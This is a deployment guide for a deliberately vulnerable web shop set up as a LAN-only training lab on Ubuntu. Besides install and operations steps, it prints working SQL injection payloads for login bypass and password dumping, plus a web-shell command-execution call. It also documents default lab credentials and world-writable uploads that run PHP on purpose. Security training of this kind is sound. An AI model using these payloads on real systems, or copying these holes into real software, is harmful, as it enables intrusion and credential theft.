# 🐧 Hosting OneMarketStartup on Ubuntu (LAN-only)

Deploys the whole stack — Apache + PHP + MySQL (frontend & PHP backend) plus the Node
shop API behind an Apache reverse-proxy — on one Ubuntu box, reachable from your LAN
on port 80 only. No port 3000 is exposed to browsers.

> ⚠️ OneMarketStartup is **deliberately vulnerable**. This setup restricts port 80 to private
> LAN ranges (10/8, 172.16/12, 192.168/16) via ufw. **Do not** open it to the public
> internet, and don't deploy it on a host you share with anything you care about.

## Architecture on Ubuntu

```
Browser (LAN) ──:80──▶ Apache ─┬─▶ /var/www/html/onemarketstartup/   (static HTML/CSS/JS)
                              ├─▶ /php/*.php                 (mod_php: admin, reviews, upload)
                              └─▶ /api/  ──proxy──▶ 127.0.0.1:3000  (Node Express API)
                                                                     │
MySQL  (shop DB, user `onemarketstartup`) ◀──────────────────────────────────┘
Node API runs as a systemd service (www-data).
```

Same codebase as the Windows/XAMPP setup; the only differences are the Apache vhost
(`deploy/onemarketstartup.conf`, which adds the reverse proxy) and that DB creds come from
Apache `SetEnv` / systemd `Environment` instead of an empty root password.

## Prerequisites

- Ubuntu 22.04 or 24.04 (any Debian derivative works with minor package-name tweaks).
- A user with `sudo`.
- The repo on the server (clone or `scp` it over).

## Deploy (one command)

```bash
cd onemarketstartup
sudo bash deploy/ubuntu-setup.sh
```

The script is idempotent — safe to re-run. It will:
1. Install `apache2`, `php` + `php-mysql` + `libapache2-mod-php`, `mysql-server`, `nodejs`, `npm`.
2. Start MySQL and import `schema.sql` (skipped if the `products` table already exists).
3. Create a dedicated MySQL user `onemarketstartup` (random password saved at `/etc/onemarketstartup/db.pass`).
4. Copy `web/` → `/var/www/html/onemarketstartup` and `node-api/` → `/opt/onemarketstartup/node-api` (+ `npm install`).
5. Install the systemd service `onemarketstartup-api` and the Apache site `onemarketstartup`, enable proxy modules.
6. Enable ufw: allow SSH + port 80 **only from private LAN ranges**.

At the end it prints the URL, e.g. `http://onemarketstartup.com/` (or `http://<server-LAN-ip>/`).

## Verify

```bash
# Node API up?
systemctl status onemarketstartup-api
curl -s http://localhost/api/products | head -c 200   # JSON product list

# PHP + DB up?
curl -s "http://localhost/php/reviews.php?product_id=1"   # [] or reviews

# Frontend loads?
curl -s -o /dev/null -w "home: %{http_code}\n" http://localhost/index.html
```

Then from another machine on the same LAN, open `http://onemarketstartup.com/` and log in
with `sam / password` (or `admin / admin123`).

## Lab accounts

| Username | Password | Role |
|---|---|---|
| `admin` | `admin123` | admin |
| `sam` | `password` | customer |
| `priya` | `priya123` | customer |
| `guest` | `guest` | customer |

## The 8 built-in vulnerabilities still work exactly as in the README — e.g.

```bash
# SQLi login bypass (proxied through Apache now)
curl -s -X POST http://onemarketstartup.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'\''#","password":"x"}'

# SQLi dump users via search
curl -s -G "http://onemarketstartup.com/api/search" \
  --data-urlencode "q=' UNION SELECT id,username,password,email,role,address FROM users -- "

# Insecure file upload -> RCE: upload shell.php via the admin upload tab, then:
curl -s "http://onemarketstartup.com/uploads/shell.php?c=id"
```

## Operations

```bash
sudo systemctl restart onemarketstartup-api        # restart Node API
sudo journalctl -u onemarketstartup-api -f         # Node API logs
sudo tail -f /var/log/apache2/onemarketstartup-error.log   # Apache/PHP errors
sudo cat /etc/onemarketstartup/db.pass             # DB password
sudo mysql -u onemarketstartup -p$(sudo cat /etc/onemarketstartup/db.pass) shop   # mysql client

# Reset the database (wipe + reseed)
sudo mysql -e "DROP DATABASE shop"
sudo bash deploy/ubuntu-setup.sh
```

## Updating the code after a change

```bash
# pull/edit, then re-sync the deployed copies:
sudo rsync -a --delete --exclude node_modules onemarketstartup/web/      /var/www/html/onemarketstartup/
sudo rsync -a --delete --exclude node_modules onemarketstartup/node-api/ /opt/onemarketstartup/node-api/
sudo systemctl restart onemarketstartup-api apache2
```

## Notes / gotchas

- **MySQL root on Ubuntu** uses socket auth, so the script creates a dedicated `onemarketstartup`
  user instead of using root (PHP/Node can't log in as root without it).
- The DB user is granted for both `localhost` (socket) and `127.0.0.1` (TCP), because
  PHP's mysqli and Node's mysql2 both connect over TCP to `127.0.0.1`.
- `uploads/` is `0777` and PHP executes there **on purpose** (that's the file-upload vuln).
- If you also want HTTPS, put the vhost behind a self-signed cert / `a2enmod ssl` and
  add a `:443` VirtualHost with the same `ProxyPass` lines.
- If `ufw enable` would lock you out, it's already configured to allow OpenSSH first —
  but double-check your SSH port if it isn't 22.
- **Windows/XAMPP still works** with these same files: `web/php/db.php` falls back to
  `root`/empty password when `DB_USER`/`DB_PASS` aren't set. To keep the *old* direct-
  `:3000` Node access on XAMPP (no reverse proxy there), set once in the browser console:
  `localStorage.setItem('apiBase','http://localhost:3000/api')`.